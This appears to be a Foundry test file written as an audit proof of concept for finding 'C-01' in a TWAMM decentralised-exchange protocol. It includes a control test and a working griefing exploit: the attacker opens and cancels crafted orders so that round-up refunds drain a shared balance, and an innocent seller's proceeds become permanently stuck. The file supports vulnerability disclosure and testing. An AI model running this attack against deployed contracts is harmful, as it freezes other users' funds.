// SPDX-License-Identifier: UNLICENSED
pragma solidity >=0.8.30;

import {CBase} from "./CBase.sol";
import {PoolKey} from "../../../src/types/poolKey.sol";
import {OrderKey} from "../../../src/types/orderKey.sol";
import {createOrderConfig} from "../../../src/types/orderConfig.sol";
import {MIN_TICK, MAX_TICK} from "../../../src/math/constants.sol";
import {ICore} from "../../../src/interfaces/ICore.sol";
import {CoreLib} from "../../../src/libraries/CoreLib.sol";
import {console2} from "forge-std/console2.sol";

/// C-01: Shared per-pair TWAMM saved balance + ceil-up refund rounding (A-05/F-04) lets a griefer who sells
/// one token drain the shared pot below what an INNOCENT opposite-side seller is owed. Because collectProceeds
/// withdraws the full purchased amount in one all-or-nothing updateSavedBalances, a tiny shortfall strands the
/// victim's ENTIRE proceeds. Works on Ethereum mainnet (no block.timestamp % 256 precondition, unlike A-06).
contract CClaims is CBase {
    using CoreLib for ICore;
    address victim = makeAddr("victim");
    address lp = makeAddr("lp");
    address attacker = makeAddr("attacker");

    function saved0() internal view returns (uint128 s0) {
        (s0,) = ICore(payable(address(core))).savedBalances(address(twamm), token0, token1, bytes32(0));
    }

    function _setup() internal returns (PoolKey memory pk, uint64 T) {
        pk = twammPoolKey();
        fund(lp, 1e30); fund(victim, 1e30); fund(attacker, 1e30);
        positions.maybeInitializePool(pk, 0);
        vm.prank(lp);
        positions.mintAndDeposit(pk, MIN_TICK, MAX_TICK, 1e24, 1e24, 0);
        T = uint64(1 << 20);
    }

    // Control: with no griefer, the victim collects their proceeds normally.
    function test_C01_control_victimCollectsWithoutAttack() public {
        (PoolKey memory pk, uint64 T) = _setup();
        OrderKey memory okv = OrderKey({token0: token0, token1: token1, config: createOrderConfig(FEE_30BPS, true, T, T + 65536)});
        vm.prank(victim); (uint256 idv, ) = orders.mintAndIncreaseSellAmount(okv, uint112(1e18), type(uint112).max);
        vm.warp(T + 1024);
        (,,, uint128 vowed) = orders.executeVirtualOrdersAndGetCurrentOrderInfo(idv, okv);
        assertGt(vowed, 0, "victim should be owed token0 proceeds");
        vm.prank(victim);
        uint128 got = orders.collectProceeds(idv, okv);
        assertEq(got, vowed, "control: victim collects full proceeds");
    }

    // Chain: griefer drains the shared pot so the victim's collectProceeds reverts and all proceeds are stuck.
    function test_C01_crossUserProceedsBrick() public {
        (PoolKey memory pk, uint64 T) = _setup();

        // Innocent victim sells token1 and is owed token0 proceeds from the shared pot.
        OrderKey memory okv = OrderKey({token0: token0, token1: token1, config: createOrderConfig(FEE_30BPS, true, T, T + 65536)});
        vm.prank(victim); (uint256 idv, ) = orders.mintAndIncreaseSellAmount(okv, uint112(1e18), type(uint112).max);

        // Attacker opens N token0-seller orders crafted so each refund rounds up (A-05/F-04 shape).
        uint64 end = T + 4096;
        uint112 amt = uint112(4 * 1e18 + 2);
        uint256 N = 20;
        uint256[] memory ids = new uint256[](N);
        uint112[] memory rates = new uint112[](N);
        OrderKey memory oka = OrderKey({token0: token0, token1: token1, config: createOrderConfig(FEE_30BPS, false, T, end)});
        for (uint256 i; i < N; i++) {
            vm.prank(attacker);
            (ids[i], rates[i]) = orders.mintAndIncreaseSellAmount(oka, amt, type(uint112).max);
        }

        vm.warp(T + 1024);
        (,,, uint128 vowed) = orders.executeVirtualOrdersAndGetCurrentOrderInfo(idv, okv);
        assertGt(vowed, 0, "victim owed token0");

        // Attacker cancels all their orders (ordinary exit); the ceil-up refunds over-draw the shared pot.
        for (uint256 i; i < N; i++) {
            vm.prank(attacker);
            try orders.decreaseSaleRate(ids[i], oka, rates[i]) {} catch {
                vm.prank(attacker);
                orders.decreaseSaleRate(ids[i], oka, rates[i] - 1);
            }
        }

        uint128 pot = saved0();
        console2.log("victim owed token0        :", vowed);
        console2.log("shared saved token0 (pot) :", pot);
        assertLt(pot, vowed, "chain: shared pot is now short of what the victim is owed");

        // The victim's ENTIRE proceeds are stranded: the all-or-nothing withdrawal reverts.
        vm.prank(victim);
        vm.expectRevert(bytes4(0x1293d6fa)); // SavedBalanceOverflow()
        orders.collectProceeds(idv, okv);

        // The shortfall is tiny but the stranded amount is the victim's whole proceeds.
        console2.log("wei of shortfall caused by griefer:", vowed - pot);
        console2.log("victim token0 proceeds permanently stuck:", vowed);
        assertGt(vowed, 1e16, "stranded proceeds >> the few-wei cause");
    }
}
